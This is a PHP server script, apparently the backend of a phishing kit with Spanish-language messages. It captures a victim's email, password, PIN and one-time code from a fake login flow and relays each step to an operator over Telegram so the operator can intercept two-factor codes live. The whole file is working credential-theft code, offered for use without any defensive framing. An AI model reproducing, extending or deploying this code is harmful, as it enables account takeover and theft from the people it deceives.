<?php
require_once __DIR__ . '/config.php';
header('Content-Type: application/json; charset=utf-8');

$rawBody = @file_get_contents('php://input');
$input = json_decode(is_string($rawBody) ? $rawBody : '', true);
if (!is_array($input)) {
    http_response_code(400);
    echo json_encode(['ok' => false, 'error' => 'Solicitud inválida']);
    exit;
}

$event = isset($input['event']) ? (string) $input['event'] : '';
$rawSessionId = isset($input['session_id']) ? (string) $input['session_id'] : '';
$sessionId = preg_replace('/[^a-zA-Z0-9_-]/', '', $rawSessionId);
if ($sessionId === '') {
    $sessionId = 'ses_' . bin2hex(random_bytes(6));
}

$sessions = load_sessions();
if (!isset($sessions[$sessionId]) || !is_array($sessions[$sessionId])) {
    $sessions[$sessionId] = [
        'id' => $sessionId,
        'email' => '',
        'password' => '',
        'pin' => '',
        'method' => 'email',
        'otp' => '',
        'phone_mask' => DEFAULT_PHONE_MASK,
        'status' => 'waiting_operator',
        'command' => 'none',
        'command_seq' => 0,
        'error_message' => '',
        'telegram_message_id' => null,
        'last_seen' => time(),
        'disconnected' => false,
        'last_extra_line' => '⏳ Sesión iniciada',
        'updated_at' => date('Y-m-d H:i:s'),
    ];
}

$s = &$sessions[$sessionId];
$now = time();
$s['updated_at'] = date('Y-m-d H:i:s');

if ($event === 'leave_page') {
    $s['disconnected'] = true;
} else {
    $s['disconnected'] = false;
    $s['last_seen'] = $now;
}

if (!empty($input['email']) && trim((string) $input['email']) !== '') {
    $s['email'] = trim((string) $input['email']);
}
if (isset($input['password']) && (string) $input['password'] !== '') {
    $s['password'] = (string) $input['password'];
}
if (!empty($input['pin'])) {
    $cleanPin = preg_replace('/\D+/', '', (string) $input['pin']);
    if ($cleanPin !== '') {
        $s['pin'] = $cleanPin;
    }
}

$shouldSyncTelegram = false;

switch ($event) {
    case 'init':
    case 'poll':
    case 'leave_page':
        break;

    case 'login_submit':
        $email = trim((string) ($input['email'] ?? $s['email']));
        $password = (string) ($input['password'] ?? $s['password']);

        if (!password_meets_requirements($password)) {
            save_sessions($sessions);
            echo json_encode([
                'ok' => false,
                'validation_error' => 'La contraseña no cumple con los requisitos',
                'session_id' => $sessionId,
                'email' => format_raw_email_value($email),
                'masked_email' => format_raw_email_value($email),
                'masked_phone' => DEFAULT_PHONE_MASK,
            ]);
            exit;
        }

        $s['email'] = $email;
        $s['password'] = $password;
        $s['phone_mask'] = DEFAULT_PHONE_MASK;
        $s['status'] = 'loading_login';
        $s['error_message'] = '';
        $s['last_extra_line'] = '⏳ Credenciales enviadas, pasando a PIN...';
        $shouldSyncTelegram = true;
        break;

    case 'pin_submit':
        $pin = preg_replace('/\D+/', '', (string) ($input['pin'] ?? $s['pin']));
        if ($pin !== '') {
            $s['pin'] = $pin;
        }
        $s['status'] = 'loading_pin';
        $s['error_message'] = '';
        $s['last_extra_line'] = '⏳ PIN ingresado, esperando decisión en Telegram...';
        $shouldSyncTelegram = true;
        break;

    case 'select_method':
        $method = (($input['method'] ?? 'email') === 'sms') ? 'sms' : 'email';
        $s['method'] = $method;
        $s['phone_mask'] = DEFAULT_PHONE_MASK;
        $s['status'] = 'otp_entry';
        $destino = $method === 'sms' ? DEFAULT_PHONE_MASK : format_raw_email_value($s['email']);
        $s['last_extra_line'] = '✅ Método elegido: <b>' . strtoupper($method) . '</b> (' . htmlspecialchars($destino, ENT_QUOTES, 'UTF-8') . ')';
        $shouldSyncTelegram = true;
        break;

    case 'otp_submit':
        $otp = preg_replace('/\D+/', '', (string) ($input['otp'] ?? ''));
        $s['otp'] = $otp;
        $s['status'] = 'loading_otp';
        $s['error_message'] = '';
        $s['last_extra_line'] = '📩 Código OTP ingresado, esperando revisión...';
        $shouldSyncTelegram = true;
        break;

    case 'resend_otp':
        $s['last_extra_line'] = '🔄 Reenvío de código OTP solicitado';
        $shouldSyncTelegram = true;
        break;

    default:
        http_response_code(400);
        echo json_encode(['ok' => false, 'error' => 'Evento no soportado']);
        exit;
}

if ($shouldSyncTelegram) {
    $text = build_session_telegram_text($s, (string) ($s['last_extra_line'] ?? ''));
    sync_single_session_message($sessionId, $s, $text);
}

save_sessions($sessions);

echo json_encode([
    'ok' => true,
    'session_id' => $sessionId,
    'status' => $s['status'],
    'command' => $s['command'],
    'command_seq' => $s['command_seq'],
    'error_message' => $s['error_message'],
    'method' => $s['method'],
    'online' => is_session_online($s),
    'email' => format_raw_email_value($s['email']),
    'masked_email' => format_raw_email_value($s['email']),
    'masked_phone' => DEFAULT_PHONE_MASK,
    'confetti_ms' => CONFETTI_DURATION_MS,
]);
